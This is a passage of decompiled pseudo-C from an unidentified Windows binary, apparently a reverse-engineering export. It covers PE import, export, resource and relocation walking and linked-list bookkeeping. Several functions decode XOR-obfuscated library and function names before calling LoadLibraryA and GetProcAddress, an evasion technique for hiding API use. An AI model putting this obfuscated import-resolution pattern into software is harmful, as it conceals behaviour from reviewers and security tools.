  if (param_1 != (char *)0x0) {
    lpLibFileName = FUN_0040c2b0(param_1);
    if (lpLibFileName != (char *)0x0) {
      pHVar1 = LoadLibraryA(lpLibFileName);
      FUN_0040f5e0(lpLibFileName);
    }
  }
  return pHVar1;
}



char * __cdecl FUN_0040c2b0(char *param_1)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  
  uVar3 = 0xffffffff;
  pcVar2 = param_1;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar2;
    pcVar2 = pcVar2 + 1;
  } while (cVar1 != '\0');
  pcVar2 = (char *)FUN_0040f650(~uVar3);
  if (pcVar2 != (char *)0x0) {
    FUN_0040c2f0(pcVar2,param_1);
  }
  return pcVar2;
}



char * __cdecl FUN_0040c2f0(char *param_1,char *param_2)

{
  char *pcVar1;
  byte *pbVar2;
  int iVar3;
  int iVar4;
  
  iVar4 = 0;
  *param_1 = *param_2;
  if (*param_2 != '\0') {
    iVar3 = (int)param_1 - (int)param_2;
    do {
      pcVar1 = param_2 + 1;
      pbVar2 = (byte *)(param_2 + iVar3);
      iVar4 = iVar4 + 1;
      param_2 = param_2 + 1;
      param_2[iVar3] = *pbVar2 ^ *pcVar1 - 1U;
    } while (*param_2 != '\0');
  }
  param_1[iVar4] = '\0';
  return param_1;
}



FARPROC __cdecl FUN_0040c330(HMODULE param_1,char *param_2)

{
  char *lpProcName;
  FARPROC pFVar1;
  
  pFVar1 = (FARPROC)0x0;
  if (param_1 != (HMODULE)0x0) {
    lpProcName = FUN_0040c2b0(param_2);
    if (lpProcName != (char *)0x0) {
      pFVar1 = GetProcAddress(param_1,lpProcName);
      FUN_0040f5e0(lpProcName);
    }
  }
  return pFVar1;
}



uint __cdecl FUN_0040c370(undefined4 *param_1,DWORD param_2,uint param_3,LPCVOID param_4)

{
  ushort uVar1;
  uint in_EAX;
  undefined2 extraout_var;
  undefined4 uVar2;
  
  if (DAT_00429448 == 100) {
    return in_EAX & 0xffff0000;
  }
  if (DAT_0042d3d0 != 1) {
    uVar1 = FUN_0040c1f0();
    if (uVar1 == 0) {
      return CONCAT22(extraout_var,uVar1);
    }
  }
  if (DAT_00429448 != 0x65) {
    uVar2 = FUN_0040c0d0(param_1,param_2,param_3,param_4);
    return uVar2;
  }
  uVar2 = FUN_0040bfb0(param_1,param_2,param_3,param_4);
  return uVar2;
}



void __cdecl FUN_0040c3e0(char *param_1)

{
  FUN_0040c400(param_1);
  return;
}



void __cdecl FUN_0040c400(char *param_1)

{
  char *pcVar1;
  int iVar2;
  uint local_8;
  undefined4 local_4;
  
  pcVar1 = param_1;
  for (iVar2 = FUN_0041ab50((undefined4 *)param_1,10,0,&local_4,&local_8,(uint *)&param_1);
      iVar2 != 0;
      iVar2 = FUN_0041ab50((undefined4 *)pcVar1,10,iVar2 + 0x28,&local_4,&local_8,(uint *)&param_1))
  {
    FUN_0040bc10(pcVar1,(uint)param_1,local_8,6);
  }
  return;
}



void __cdecl FUN_0040c470(char *param_1)

{
  FUN_0040c490(param_1);
  return;
}



void __cdecl FUN_0040c490(char *param_1)

{
  char *pcVar1;
  int iVar2;
  uint local_8;
  undefined4 local_4;
  
  pcVar1 = param_1;
  for (iVar2 = FUN_0041ab50((undefined4 *)param_1,2,0,&local_4,&local_8,(uint *)&param_1);
      iVar2 != 0;
      iVar2 = FUN_0041ab50((undefined4 *)pcVar1,2,iVar2 + 0x28,&local_4,&local_8,(uint *)&param_1))
  {
    FUN_0040bc10(pcVar1,(uint)param_1,local_8,5);
  }
  return;
}



void __cdecl FUN_0040c500(char *param_1)

{
  FUN_0040c520(param_1);
  return;
}



void __cdecl FUN_0040c520(char *param_1)

{
  char *pcVar1;
  int iVar2;
  uint local_8;
  undefined4 local_4;
  
  pcVar1 = param_1;
  for (iVar2 = FUN_0041ab50((undefined4 *)param_1,1,0,&local_4,&local_8,(uint *)&param_1);
      iVar2 != 0;
      iVar2 = FUN_0041ab50((undefined4 *)pcVar1,1,iVar2 + 0x28,&local_4,&local_8,(uint *)&param_1))
  {
    FUN_0040bc10(pcVar1,(uint)param_1,local_8,4);
  }
  return;
}



void __cdecl FUN_0040c590(char *param_1,char *param_2,uint param_3)

{
  char *pcVar1;
  char *pcVar2;
  uint uVar3;
  short sVar4;
  undefined4 *puVar5;
  char *pcVar6;
  
  uVar3 = param_3;
  pcVar2 = param_2;
  pcVar1 = param_1;
  if (param_3 != 0) {
    FUN_0040bc10(param_1,(uint)param_2,param_3,7);
    FUN_0041ac40((undefined4 *)pcVar1,&param_1,&param_3,(uint *)&param_2);
    puVar5 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar5 != (undefined4 *)0x0) {
      sVar4 = FUN_0040bbf0(pcVar1);
      pcVar6 = param_1;
      if (sVar4 != 0) {
        pcVar6 = param_2;
      }
      FUN_0040c180((undefined4 *)pcVar1,(DWORD)pcVar6,param_3,puVar5);
      FUN_0040c640(pcVar1,(int *)(pcVar2 + ((int)puVar5 - (int)param_2)),uVar3);
      FUN_0040f5e0((undefined *)puVar5);
    }
  }
  return;
}



void __cdecl FUN_0040c640(char *param_1,int *param_2,int param_3)

{
  uint uVar1;
  
  uVar1 = FUN_0041a500((undefined4 *)param_1);
  for (; param_3 != 0; param_3 = param_3 + -0x18) {
    FUN_0040bc10(param_1,*param_2 - uVar1,((param_2[1] + param_2[4]) - *param_2) + 1,7);
    FUN_0040c6b0(param_1,(int)param_2,uVar1);
    FUN_0040bc10(param_1,param_2[2] - uVar1,4,7);
    param_2 = param_2 + 6;
  }
  return;
}



void __cdecl FUN_0040c6b0(char *param_1,int param_2,uint param_3)

{
  int *piVar1;
  int iVar2;
  char *pcVar3;
  short sVar4;
  undefined4 *puVar5;
  int *piVar6;
  uint uVar7;
  int iVar8;
  char *local_4;
  
  uVar7 = param_3;
  pcVar3 = param_1;
  if (((*(int *)(param_2 + 0xc) != 0) &&
      (FUN_0041aa00((undefined4 *)param_1,*(int *)(param_2 + 0xc) - param_3,&local_4,&param_3,
                    &param_1), param_3 != 0)) &&
     (puVar5 = (undefined4 *)FUN_0040f650(param_3), puVar5 != (undefined4 *)0x0)) {
    iVar8 = 1;
    sVar4 = FUN_0040bbf0(pcVar3);
    if (sVar4 != 0) {
      local_4 = param_1;
    }
    FUN_0040c180((undefined4 *)pcVar3,(DWORD)local_4,param_3,puVar5);
    uVar7 = *(int *)(param_2 + 0xc) - uVar7;
    piVar6 = (int *)((int)puVar5 + (uVar7 - (int)param_1));
    iVar2 = *piVar6;
    while (iVar2 != 0) {
      piVar1 = piVar6 + 1;
      piVar6 = piVar6 + 1;
      iVar8 = iVar8 + 1;
      iVar2 = *piVar1;
    }
    FUN_0040bc10(pcVar3,uVar7,iVar8 * 4,7);
    FUN_0040f5e0((undefined *)puVar5);
  }
  return;
}



void __cdecl FUN_0040c780(char *param_1,char *param_2,uint param_3)

{
  char *pcVar1;
  char *pcVar2;
  short sVar3;
  undefined4 *puVar4;
  char *pcVar5;
  
  pcVar2 = param_2;
  pcVar1 = param_1;
  if (param_3 != 0) {
    FUN_0040bc10(param_1,(uint)param_2,param_3,0);
    FUN_0041ac10((undefined4 *)pcVar1,&param_1,&param_3,(uint *)&param_2);
    puVar4 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar4 != (undefined4 *)0x0) {
      sVar3 = FUN_0040bbf0(pcVar1);
      pcVar5 = param_1;
      if (sVar3 != 0) {
        pcVar5 = param_2;
      }
      FUN_0040c180((undefined4 *)pcVar1,(DWORD)pcVar5,param_3,puVar4);
      FUN_0040c820(pcVar1,(int)pcVar2,(int)puVar4 - (int)param_2);
      FUN_0040f5e0((undefined *)puVar4);
    }
  }
  return;
}



void __cdecl FUN_0040c820(char *param_1,int param_2,int param_3)

{
  char cVar1;
  uint uVar2;
  uint uVar3;
  char *pcVar4;
  
  uVar3 = 0xffffffff;
  uVar2 = *(uint *)(param_3 + 0xc + param_2);
  pcVar4 = (char *)(param_3 + uVar2);
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
  } while (cVar1 != '\0');
  FUN_0040bc10(param_1,uVar2,~uVar3,0);
  FUN_0040bc10(param_1,*(uint *)(param_3 + 0x1c + param_2),*(int *)(param_3 + 0x14 + param_2) << 2,0
              );
  FUN_0040c8a0(param_1,*(uint *)(param_3 + 0x20 + param_2),param_3,
               *(int *)(param_3 + 0x18 + param_2));
  FUN_0040bc10(param_1,*(uint *)(param_3 + 0x24 + param_2),*(int *)(param_3 + 0x14 + param_2) << 1,0
              );
  return;
}



void __cdecl FUN_0040c8a0(char *param_1,uint param_2,int param_3,int param_4)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  uint *puVar4;
  char *pcVar5;
  
  iVar2 = param_3;
  puVar4 = (uint *)(param_3 + param_2);
  if (param_4 != 0) {
    param_3 = param_4;
    do {
      uVar3 = 0xffffffff;
      pcVar5 = (char *)(iVar2 + *puVar4);
      do {
        if (uVar3 == 0) break;
        uVar3 = uVar3 - 1;
        cVar1 = *pcVar5;
        pcVar5 = pcVar5 + 1;
      } while (cVar1 != '\0');
      FUN_0040bc10(param_1,*puVar4,~uVar3,0);
      puVar4 = puVar4 + 1;
      param_3 = param_3 + -1;
    } while (param_3 != 0);
  }
  FUN_0040bc10(param_1,param_2,param_4 * 4,0);
  return;
}



void __cdecl FUN_0040c910(char *param_1,char *param_2,uint param_3)

{
  char *pcVar1;
  char *pcVar2;
  short sVar3;
  undefined4 *puVar4;
  char *pcVar5;
  
  pcVar2 = param_2;
  pcVar1 = param_1;
  if (param_3 != 0) {
    FUN_0040bc10(param_1,(uint)param_2,(param_3 & 1) + param_3,2);
    FUN_0041ab80((undefined4 *)pcVar1,5,&param_1,&param_3,(uint *)&param_2);
    puVar4 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar4 != (undefined4 *)0x0) {
      sVar3 = FUN_0040bbf0(pcVar1);
      pcVar5 = param_1;
      if (sVar3 != 0) {
        pcVar5 = param_2;
      }
      FUN_0040c180((undefined4 *)pcVar1,(DWORD)pcVar5,param_3,puVar4);
      FUN_0040c9c0(pcVar1,(uint)pcVar2,(int)puVar4 - (int)param_2,(int)pcVar2);
      FUN_0040f5e0((undefined *)puVar4);
    }
  }
  return;
}



void __cdecl FUN_0040c9c0(char *param_1,uint param_2,int param_3,int param_4)

{
  int iVar1;
  
  iVar1 = (uint)*(ushort *)(param_3 + 0xe + param_2) + (uint)*(ushort *)(param_3 + 0xc + param_2);
  if (iVar1 != 0) {
    do {
      FUN_0040ca20(param_1,param_2 + 0x10,param_3,param_4);
      iVar1 = iVar1 + -1;
    } while (iVar1 != 0);
  }
  FUN_0040bc10(param_1,param_2,0x10,2);
  return;
}



void __cdecl FUN_0040ca20(char *param_1,uint param_2,int param_3,int param_4)

{
  uint uVar1;
  
  if ((*(uint *)(param_3 + param_2) & 0x80000000) != 0) {
    FUN_0040caa0(param_1,(*(uint *)(param_3 + param_2) & 0x7fffffff) + param_4,param_3);
  }
  uVar1 = *(uint *)(param_3 + 4 + param_2);
  if ((uVar1 & 0x80000000) == 0) {
    FUN_0040cad0(param_1,(uVar1 & 0x7fffffff) + param_4,param_3);
  }
  else {
    FUN_0040c9c0(param_1,(uVar1 & 0x7fffffff) + param_4,param_3,param_4);
  }
  FUN_0040bc10(param_1,param_2,8,2);
  return;
}



void __cdecl FUN_0040caa0(char *param_1,uint param_2,int param_3)

{
  FUN_0040bc10(param_1,param_2,(uint)*(ushort *)(param_3 + param_2) * 2 + 2,2);
  return;
}



void __cdecl FUN_0040cad0(char *param_1,uint param_2,int param_3)

{
  FUN_0040bc10(param_1,*(uint *)(param_3 + param_2),*(int *)(param_3 + 4 + param_2),2);
  FUN_0040bc10(param_1,param_2,0x10,2);
  return;
}



void __cdecl FUN_0040cb10(uint *param_1,uint *param_2,uint param_3)

{
  uint *puVar1;
  uint *puVar2;
  short sVar3;
  undefined4 *puVar4;
  uint *puVar5;
  uint local_4;
  
  puVar2 = param_2;
  puVar1 = param_1;
  if (param_3 != 0) {
    FUN_0040bc10((char *)param_1,(uint)param_2,(param_3 & 1) + param_3,1);
    FUN_0041abb0(puVar1,&param_1,&param_3,(uint *)&param_2,&local_4);
    puVar4 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar4 != (undefined4 *)0x0) {
      sVar3 = FUN_0040bbf0((char *)puVar1);
      puVar5 = param_1;
      if (sVar3 != 0) {
        puVar5 = param_2;
      }
      FUN_0040c180(puVar1,(DWORD)puVar5,param_3,puVar4);
      FUN_0040cbd0((char *)puVar1,(int)puVar2,(int)puVar4 - (int)param_2,param_2,param_3);
      FUN_0040f5e0((undefined *)puVar4);
    }
  }
  return;
}



void __cdecl FUN_0040cbd0(char *param_1,int param_2,int param_3,uint *param_4,int param_5)

{
  uint *puVar1;
  char cVar2;
  uint uVar3;
  uint *puVar4;
  char *pcVar5;
  
  puVar4 = (uint *)(param_3 + param_2);
LAB_0040cbe3:
  do {
    if ((puVar4[1] == 0) && (puVar4[3] == 0)) {
      return;
    }
    uVar3 = 0xffffffff;
    pcVar5 = (char *)(param_3 + puVar4[3]);
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar2 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar2 != '\0');
    FUN_0040bc10(param_1,puVar4[3],(~uVar3 & 1) + ~uVar3,1);
    FUN_0040cc80(param_1,*puVar4,param_3,0);
    uVar3 = puVar4[4];
    puVar1 = (uint *)(param_3 + uVar3);
    if ((param_4 <= puVar1) && (puVar1 < (uint *)(param_5 + (int)param_4))) {
      if ((param_4 <= (uint *)*puVar1) && ((uint *)*puVar1 < (uint *)(param_5 + (int)param_4))) {
        FUN_0040cc80(param_1,uVar3,param_3,0);
        puVar4 = puVar4 + 5;
        goto LAB_0040cbe3;
      }
      FUN_0040cc80(param_1,uVar3,param_3,1);
    }
    puVar4 = puVar4 + 5;
  } while( true );
}



void __cdecl FUN_0040cc80(char *param_1,uint param_2,int param_3,short param_4)

{
  uint *puVar1;
  char cVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  int local_4;
  
  if (param_2 != 0) {
    local_4 = 1;
    iVar5 = param_3 + param_2;
    uVar3 = *(uint *)(param_3 + param_2);
    while (uVar3 != 0) {
      local_4 = local_4 + 1;
      if ((param_4 == 0) && ((uVar3 & 0x80000000) == 0)) {
        uVar4 = 0xffffffff;
        pcVar6 = (char *)(param_3 + 2 + uVar3);
        do {
          if (uVar4 == 0) break;
          uVar4 = uVar4 - 1;
          cVar2 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar2 != '\0');
        FUN_0040bc10(param_1,uVar3,(~uVar4 + 2 & 1) + ~uVar4 + 2,1);
      }
      puVar1 = (uint *)(iVar5 + 4);
      iVar5 = iVar5 + 4;
      uVar3 = *puVar1;
    }
    FUN_0040bc10(param_1,param_2,local_4 * 4,1);
  }
  return;
}



void __cdecl FUN_0040cd20(char *param_1,char *param_2,uint param_3)

{
  char *pcVar1;
  char *pcVar2;
  short sVar3;
  undefined4 *puVar4;
  char *pcVar5;
  
  pcVar2 = param_2;
  pcVar1 = param_1;
  if (param_3 != 0) {
    FUN_0040bc10(param_1,(uint)param_2,(param_3 & 1) + param_3,1);
    FUN_0041abe0((undefined4 *)pcVar1,&param_1,&param_3,(uint *)&param_2);
    puVar4 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar4 != (undefined4 *)0x0) {
      sVar3 = FUN_0040bbf0(pcVar1);
      pcVar5 = param_1;
      if (sVar3 != 0) {
        pcVar5 = param_2;
      }
      FUN_0040c180((undefined4 *)pcVar1,(DWORD)pcVar5,param_3,puVar4);
      FUN_0040cdd0(pcVar1,(uint)pcVar2,(int)puVar4 - (int)param_2,(uint)param_2,param_3);
      FUN_0040f5e0((undefined *)puVar4);
    }
  }
  return;
}



void __cdecl FUN_0040cdd0(char *param_1,uint param_2,int param_3,uint param_4,int param_5)

{
  uint *puVar1;
  char cVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  int local_4;
  
  if (param_2 != 0) {
    uVar3 = *(uint *)(param_3 + param_2);
    iVar5 = param_3 + param_2;
    local_4 = 1;
    while (uVar3 != 0) {
      local_4 = local_4 + 1;
      if (((param_4 <= uVar3) && (uVar3 < param_5 + param_4)) && ((uVar3 & 0x80000000) == 0)) {
        uVar4 = 0xffffffff;
        pcVar6 = (char *)(param_3 + 2 + uVar3);
        do {
          if (uVar4 == 0) break;
          uVar4 = uVar4 - 1;
          cVar2 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar2 != '\0');
        FUN_0040bc10(param_1,uVar3,(~uVar4 + 2 & 1) + ~uVar4 + 2,1);
      }
      puVar1 = (uint *)(iVar5 + 4);
      iVar5 = iVar5 + 4;
      uVar3 = *puVar1;
    }
    FUN_0040bc10(param_1,param_2,local_4 * 4,1);
  }
  return;
}



undefined4 * __cdecl FUN_0040ce80(undefined4 param_1)

{
  undefined4 *puVar1;
  int *piVar2;
  
  puVar1 = (undefined4 *)FUN_0040f650(0x10);
  if (puVar1 != (undefined4 *)0x0) {
    puVar1[2] = 0;
    puVar1[3] = 0;
    piVar2 = FUN_0040cfe0(0,0,param_1);
    *puVar1 = piVar2;
    if (piVar2 != (int *)0x0) {
      piVar2 = FUN_0040cfe0(0xffffffff,0,param_1);
      puVar1[1] = piVar2;
      if (piVar2 != (int *)0x0) {
        ((undefined4 *)*puVar1)[1] = piVar2;
        *(undefined4 *)(puVar1[1] + 8) = *puVar1;
        return puVar1;
      }
      FUN_0040d030((undefined4 *)*puVar1);
    }
    FUN_0040f5e0((undefined *)puVar1);
  }
  return (undefined4 *)0x0;
}



undefined4 __cdecl FUN_0040cf00(undefined4 *param_1)

{
  undefined4 *puVar1;
  uint uVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 local_20 [8];
  
  puVar4 = (undefined4 *)&stack0xffffffdc;
  iVar3 = 0;
  do {
    puVar4 = puVar4 + 1;
    puVar1 = FUN_0040ce80(iVar3);
    *puVar4 = puVar1;
    if (puVar1 == (undefined4 *)0x0) {
      uVar2 = FUN_0040cf90(local_20);
      return uVar2 & 0xffff0000;
    }
    iVar3 = iVar3 + 1;
  } while (iVar3 < 8);
  puVar4 = local_20;
  for (iVar3 = 8; iVar3 != 0; iVar3 = iVar3 + -1) {
    *param_1 = *puVar4;
    puVar4 = puVar4 + 1;
    param_1 = param_1 + 1;
  }
  return CONCAT22((short)((uint)puVar1 >> 0x10),1);
}



void __cdecl FUN_0040cf60(undefined4 *param_1)

{
  if (param_1 != (undefined4 *)0x0) {
    FUN_0040d030((undefined4 *)*param_1);
    FUN_0040d030((undefined4 *)param_1[1]);
    FUN_0040f5e0((undefined *)param_1);
  }
  return;
}



void __cdecl FUN_0040cf90(undefined4 *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined4 local_20 [8];
  
  puVar2 = param_1;
  puVar3 = local_20;
  for (iVar1 = 8; iVar1 != 0; iVar1 = iVar1 + -1) {
    *puVar3 = *puVar2;
    puVar2 = puVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  puVar2 = local_20;
  iVar1 = 8;
  do {
    FUN_0040cf60((undefined4 *)*puVar2);
    puVar2 = puVar2 + 1;
    iVar1 = iVar1 + -1;
  } while (iVar1 != 0);
  for (iVar1 = 8; iVar1 != 0; iVar1 = iVar1 + -1) {
    *param_1 = 0;
    param_1 = param_1 + 1;
  }
  return;
}



int * __cdecl FUN_0040cfe0(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int *piVar1;
  int iVar2;
  
  piVar1 = (int *)FUN_0040f650(0xc);
  if (piVar1 != (int *)0x0) {
    piVar1[1] = 0;
    piVar1[2] = 0;
    iVar2 = FUN_0040da00(param_1,param_2,param_3);
    if (iVar2 != 0) {
      *piVar1 = iVar2;
      return piVar1;
    }
    FUN_0040f5e0((undefined *)piVar1);
  }
  return (int *)0x0;
}



void __cdecl FUN_0040d030(undefined4 *param_1)

{
  FUN_0040da30((undefined *)*param_1);
  FUN_0040f5e0((undefined *)param_1);
  return;
}



undefined4 __cdecl FUN_0040d050(int *param_1,uint param_2,int param_3,uint param_4)

{
  undefined4 *puVar1;
  
  puVar1 = FUN_0040d280(param_1,param_2,param_3,param_4);
  if (puVar1 != (undefined4 *)0x0) {
    param_1[2] = (int)puVar1;
    return CONCAT22((short)((uint)puVar1 >> 0x10),1);
  }
  return 0;
}



undefined4 __cdecl FUN_0040d080(undefined4 *param_1,uint param_2,int param_3,int param_4)

{
  undefined4 *puVar1;
  undefined2 extraout_var;
  
  puVar1 = (undefined4 *)param_1[2];
  if (puVar1 == (undefined4 *)0x0) {
    puVar1 = (undefined4 *)*param_1;
  }
  puVar1 = FUN_0040d3f0(puVar1,param_2,param_3,param_4);
  if (puVar1 != (undefined4 *)0x0) {
    FUN_0040da40((uint *)*puVar1,param_2,param_3);
    FUN_0040d1b0((int)param_1,puVar1);
    param_1[2] = puVar1;
    return CONCAT22(extraout_var,1);
  }
  return 0;
}



undefined4 __cdecl
FUN_0040d0e0(undefined4 *param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int *piVar2;
  undefined2 extraout_var;
  
  puVar1 = (undefined4 *)param_1[2];
  if (puVar1 == (undefined4 *)0x0) {
    puVar1 = (undefined4 *)*param_1;
  }
  puVar1 = FUN_0040d3b0(puVar1,param_2);
  if (puVar1 != (undefined4 *)0x0) {
    piVar2 = FUN_0040cfe0(param_2,param_3,param_4);
    FUN_0040d140((int)puVar1,piVar2);
    param_1[2] = puVar1[2];
    return CONCAT22(extraout_var,1);
  }
  return 0;
}



bool __cdecl FUN_0040d140(int param_1,undefined4 *param_2)

{
  int iVar1;
  
  if (param_2 != (undefined4 *)0x0) {
    param_2[1] = param_1;
    iVar1 = *(int *)(param_1 + 8);
    param_2[2] = iVar1;
    *(undefined4 **)(iVar1 + 4) = param_2;
    *(undefined4 **)(param_1 + 8) = param_2;
    FUN_0040d180(param_2);
  }
  return param_2 != (undefined4 *)0x0;
}



uint __cdecl FUN_0040d180(undefined4 *param_1)

{
  uint uVar1;
  
  uVar1 = 0;
  if (param_1 != (undefined4 *)0x0) {
    uVar1 = FUN_0040dc60((uint *)*param_1,*(int **)param_1[2],*(uint **)param_1[1]);
  }
  return uVar1;
}



void __cdecl FUN_0040d1b0(int param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  bool bVar2;
  bool bVar3;
  
  do {
    uVar1 = FUN_0040dc20((int *)*param_2,*(int **)param_2[2]);
    bVar2 = (short)uVar1 != 0;
    if (bVar2) {
      FUN_0040da60((uint *)*param_2,*(uint **)param_2[2]);
      FUN_0040d240(param_1,(undefined4 *)param_2[2]);
    }
    uVar1 = FUN_0040dc20((int *)*param_2,*(int **)param_2[1]);
    bVar3 = (short)uVar1 != 0;
    if (bVar3) {
      FUN_0040da60((uint *)*param_2,*(uint **)param_2[1]);
      FUN_0040d240(param_1,(undefined4 *)param_2[1]);
    }
  } while (bVar3 || bVar2);
  return;
}



void __cdecl FUN_0040d240(int param_1,undefined4 *param_2)

{
  if (param_2 == *(undefined4 **)(param_1 + 8)) {
    *(undefined4 *)(param_1 + 8) = (*(undefined4 **)(param_1 + 8))[2];
  }
  if (param_2 == *(undefined4 **)(param_1 + 0xc)) {
    *(undefined4 *)(param_1 + 0xc) = (*(undefined4 **)(param_1 + 0xc))[2];
  }
  *(undefined4 *)(param_2[2] + 4) = param_2[1];
  *(undefined4 *)(param_2[1] + 8) = param_2[2];
  FUN_0040d030(param_2);
  return;
}



undefined4 * __cdecl FUN_0040d280(int *param_1,uint param_2,int param_3,uint param_4)

{
  bool bVar1;
  undefined3 extraout_var;
  uint uVar2;
  undefined4 *puVar3;
  
  puVar3 = (undefined4 *)param_1[2];
  if ((puVar3 != (undefined4 *)0x0) ||
     (puVar3 = (undefined4 *)*param_1, puVar3 != (undefined4 *)0x0)) {
    while (bVar1 = FUN_0040db00((uint *)*puVar3,param_2), (short)CONCAT31(extraout_var,bVar1) == 0)
    {
      uVar2 = FUN_0040da80((uint *)*puVar3,param_2,param_3,param_4);
      if ((short)uVar2 != 0) {
        return puVar3;
      }
      puVar3 = (undefined4 *)puVar3[1];
      if (puVar3 == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
    }
  }
  return (undefined4 *)0x0;
}



void __cdecl FUN_0040d2f0(int *param_1)

{
  int iVar1;
  
  iVar1 = *(int *)(*param_1 + 4);
  if (iVar1 != param_1[1]) {
    do {
      iVar1 = *(int *)(iVar1 + 4);
      FUN_0040d240((int)param_1,*(undefined4 **)(iVar1 + 8));
    } while (iVar1 != param_1[1]);
  }
  return;
}



void __cdecl FUN_0040d320(undefined4 *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined4 local_20 [8];
  
  puVar2 = (undefined4 *)&stack0xffffffdc;
  puVar3 = local_20;
  for (iVar1 = 8; iVar1 != 0; iVar1 = iVar1 + -1) {
    *puVar3 = *param_1;
    param_1 = param_1 + 1;
    puVar3 = puVar3 + 1;
  }
  iVar1 = 8;
  do {
    puVar2 = puVar2 + 1;
    FUN_0040d2f0((int *)*puVar2);
    iVar1 = iVar1 + -1;
  } while (iVar1 != 0);
  return;
}



void __cdecl FUN_0040d360(int *param_1,uint param_2,uint param_3)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  
  puVar2 = *(undefined4 **)(*param_1 + 4);
  while (puVar2 != (undefined4 *)0x0) {
    if ((puVar2 == (undefined4 *)param_1[1]) ||
       (uVar3 = FUN_0040dca0((uint *)*puVar2,param_2,param_3), (short)uVar3 != 0)) {
      puVar2 = (undefined4 *)puVar2[1];
    }
    else {
      puVar1 = (undefined4 *)puVar2[1];
      FUN_0040d240((int)param_1,puVar2);
      puVar2 = puVar1;
    }
  }
  return;
}



undefined4 * __cdecl FUN_0040d3b0(undefined4 *param_1,uint param_2)

{
  bool bVar1;
  undefined3 extraout_var;
  
  if (param_1 == (undefined4 *)0x0) {
    return (undefined4 *)0x0;
  }
  do {
    bVar1 = FUN_0040db00((uint *)*param_1,param_2);
    if ((short)CONCAT31(extraout_var,bVar1) != 0) {
      return param_1;
    }
    param_1 = (undefined4 *)param_1[1];
  } while (param_1 != (undefined4 *)0x0);
  return (undefined4 *)0x0;
}



undefined4 * __cdecl FUN_0040d3f0(undefined4 *param_1,uint param_2,int param_3,int param_4)

{
  bool bVar1;
  undefined4 uVar2;
  undefined3 extraout_var;
  
  if (param_1 != (undefined4 *)0x0) {
    while( true ) {
      uVar2 = FUN_0040dbe0((int *)*param_1,param_2,param_3,param_4);
      if ((short)uVar2 != 0) {
        return param_1;
      }
      bVar1 = FUN_0040db00((uint *)*param_1,param_2);
      if ((short)CONCAT31(extraout_var,bVar1) != 0) break;
      param_1 = (undefined4 *)param_1[1];
      if (param_1 == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
    }
  }
  return (undefined4 *)0x0;
}



uint __cdecl FUN_0040d450(undefined4 *param_1,uint *param_2,uint *param_3)

{
  undefined4 *puVar1;
  uint *puVar2;
  uint *puVar3;
  undefined4 *puVar4;
  uint uVar5;
  
  puVar2 = param_2;
  puVar1 = param_1;
  puVar4 = FUN_0040d4c0(param_1,*param_2);
  puVar4 = FUN_0040d3b0(puVar4,*puVar2);
  puVar3 = param_3;
  if (puVar4 == (undefined4 *)0x0) {
    return 0;
  }
  param_2 = (uint *)*puVar2;
  param_1 = (undefined4 *)*param_3;
  uVar5 = FUN_0040d500(puVar4,(uint *)&param_2,(uint *)&param_1);
  if ((short)uVar5 == 1) {
    *puVar2 = (uint)param_2;
    *puVar3 = (uint)param_1;
    puVar1[3] = puVar4;
  }
  return uVar5;
}



undefined4 * __cdecl FUN_0040d4c0(undefined4 *param_1,uint param_2)

{
  uint uVar1;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)param_1[3];
  if ((param_2 == 0) || (puVar2 == (undefined4 *)0x0)) {
    puVar2 = (undefined4 *)*param_1;
  }
  else {
    while( true ) {
      uVar1 = FUN_0040dae0((uint *)*puVar2,param_2);
      if ((short)uVar1 != 0) break;
      puVar2 = (undefined4 *)puVar2[2];
      if (puVar2 == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
    }
  }
  return puVar2;
}



uint __cdecl FUN_0040d500(undefined4 *param_1,uint *param_2,uint *param_3)

{
  short sVar1;
  uint in_EAX;
  uint uVar2;
  
  if (param_1 != (undefined4 *)0x0) {
    uVar2 = FUN_0040dba0(*(int **)param_1[2],*param_2);
    *param_2 = uVar2;
    uVar2 = FUN_0040db10((uint *)*param_1,uVar2);
    sVar1 = (short)uVar2;
    while (sVar1 != 0) {
      uVar2 = FUN_0040db50((int *)*param_1);
      *param_2 = uVar2;
      param_1 = (undefined4 *)param_1[1];
      uVar2 = FUN_0040db10((uint *)*param_1,uVar2);
      sVar1 = (short)uVar2;
    }
    uVar2 = FUN_0040dbc0((int *)*param_1,*param_3);
    *param_3 = uVar2;
    return (uint)(*param_2 <= uVar2);
  }
  return in_EAX & 0xffff0000;
}



undefined4 __cdecl FUN_0040d580(undefined4 *param_1,uint *param_2,uint *param_3,uint param_4)

{
  int *piVar1;
  uint uVar2;
  
  piVar1 = FUN_0040d4c0(param_1,*param_2);
  piVar1 = FUN_0040d610(piVar1,*param_2,*param_3,param_4);
  uVar2 = 0;
  if (piVar1 != (int *)0x0) {
    uVar2 = FUN_0040dca0((uint *)*piVar1,*param_2,*param_3);
